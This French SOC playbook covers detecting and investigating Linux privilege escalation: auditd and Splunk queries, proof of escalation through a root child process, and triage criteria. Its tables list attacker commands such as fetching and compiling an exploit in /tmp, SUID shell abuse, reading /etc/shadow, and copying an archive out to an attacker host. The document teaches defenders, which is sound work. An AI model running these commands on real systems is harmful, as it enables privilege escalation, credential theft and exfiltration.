# Playbook 22 — Élévation de privilèges (Linux)

L'alerte signale une tentative de passer **root** : exploit compilé dans `/tmp`, abus d'un binaire **SUID**, usage suspect de `sudo` ou `su`, ou un processus root dont le parent est un utilisateur standard. Il est impossible de connaître tous les exploits : on détecte les **comportements** qui encadrent l'escalade.

| Élément | Valeur |
|:--|:--|
| **Exemples d'alertes** | « Possible privilege escalation », « Exploit compiled in /tmp », « SUID binary abuse », « Unexpected root shell » |
| **Sources** | auditd, `auth.log` (`sudo`, `su`), historique Bash, EDR |
| **MITRE ATT&CK** | T1068 (exploitation pour élévation), T1548.001 (SUID / SGID), T1548.003 (sudo) |
| **Gravité par défaut** | **High** ; **Critical** si le passage en root est confirmé |

---

## Étape 1 — Identifier le comportement

```text
Discovery ─► Téléchargement et compilation dans /tmp ─► Exécution de l'exploit ─► Actions en root
```

| Phase | Commandes typiques |
|:--|:--|
| **Recherche de faiblesses** | `uname -r`, `sudo -l`, `find / -perm -4000 -type f 2>/dev/null`, `crontab -l`, `ls -la /etc/ssh` |
| **Recherche des défenses** | `ps aux \| egrep "edr\|splunk\|elastic"` |
| **Préparation** | `wget http://…/exploit.c -O /tmp/x.c`, `gcc /tmp/x.c -o /tmp/x`, `chmod +x /tmp/x` |
| **Exploitation** | `/tmp/x`, `/bin/env /bin/bash -p` (SUID), `ssh root@127.0.0.1 -i <clé trouvée>` |

```bash
ausearch -i -x gcc
ausearch -i -x chmod | grep /tmp
ausearch -i | grep -E "perm -4000|sudo -l"
```

---

## Étape 2 — Prouver le passage en root

Le signe décisif : un processus lancé par un **utilisateur standard** dont un **enfant** tourne avec **`uid=root`**.

| Étape | Commande | Ce qu'on voit |
|:--|:--|:--|
| 1 | `ausearch -i -x <exploit>` | `serviceuser` lance l'exploit (PID 24304) |
| 2 | `ausearch -i --ppid 24304` | Un **`bash` en `uid=root`** apparaît : **escalade réussie** |
| 3 | `ausearch -i --ppid <pid_bash_root>` | Les actions de l'attaquant en root |

Côté `auth.log` :

```spl
index=* source="*auth.log" ("sudo:" OR "su:")
| rex "sudo:\s+(?<original_user>\S+)"
| rex "USER=(?<escalated_user>\S+)"
| table _time, host, original_user, escalated_user, _raw
```

> [!NOTE]
> `auth.log` montre **que** le passage en root a eu lieu (`sudo`, `su`), pas **comment**. Un exploit noyau ou SUID n'y laisse souvent **rien** : auditd est indispensable.

---

## Étape 3 — Qu'a fait l'attaquant en root ?

| Action | Exemple | Gravité |
|:--|:--|:--|
| Lecture des secrets | `cat /etc/shadow`, clés SSH, `.env` | Identifiants à réinitialiser |
| Archivage | `tar czf dump.tar.gz /root /etc/` | Préparation d'**exfiltration** |
| Exfiltration | `scp dump.tar.gz attacker@…:~` | Playbook [18](18-Playbook_Exfiltration.md) |
| Persistance | Cron, systemd, compte, clé SSH | Playbook [23](23-Playbook_Persistance_Linux.md) |

---

## Étape 4 — Identifier la faiblesse exploitée

| Faiblesse | Indice |
|:--|:--|
| **Noyau / logiciel non patché** | Exploit connu (ex. **PwnKit**, CVE-2021-4034) téléchargé |
| **Binaire SUID** mal configuré | `find -perm -4000` puis appel du binaire avec `-p` |
| **Clé SSH** lisible | `ssh root@127.0.0.1 -i …` |
| **sudo** trop permissif | `sudo -l` puis abus d'un binaire autorisé |
| **Mot de passe** en clair | `.env`, historique, scripts |

---

## Vrai ou faux positif ?

| True Positive si… | False Positive si… |
|:--|:--|
| Exploit compilé dans `/tmp` par un compte de service (`www-data`) | Admin qui compile un outil légitime dans son dossier |
| Enfant en `uid=root` d'un processus non privilégié | `sudo` utilisé par un admin habilité, avec une commande attendue |
| Passage en root suivi d'archivage ou d'envoi de données | Mise à jour système planifiée |

---

## Les IOC à relever

Compte de départ, exploit ou technique (fichier + hash), commandes en root, fichiers lus ou archivés, destination d'exfiltration, persistance créée.

---

## Escalader

Passage en root **confirmé** : **escalade immédiate**, le serveur est entièrement compromis. Tentative **sans succès** : escalader aussi, l'attaquant dispose déjà d'un accès initial.

---

## Vu dans le cours

| Cours | Ce qu'on y a vu |
|:--|:--|
| [10.7 — Élévation de privilèges](../01-Cours/10-Linux_Security_Monitoring/10.7-Privilege_Escalation.md) | PwnKit, SUID `env -p`, clé SSH exposée ; preuve par un enfant `uid=root` |
| [13.5 — Alerte d'accès initial](../01-Cours/13-SIEM_Triage_for_SOC/13.5-Initial_Access_Alert.md) | Requête SPL `sudo` avec `original_user` / `escalated_user` |

---

> [!TIP]
> **À retenir**
> - Détecter les **comportements** : reconnaissance, **compilation dans `/tmp`**, exécution, actions en root.
> - Preuve : un **enfant en `uid=root`** d'un processus lancé par un utilisateur standard.
> - `auth.log` montre `sudo` / `su`, pas les exploits : **auditd** est indispensable.
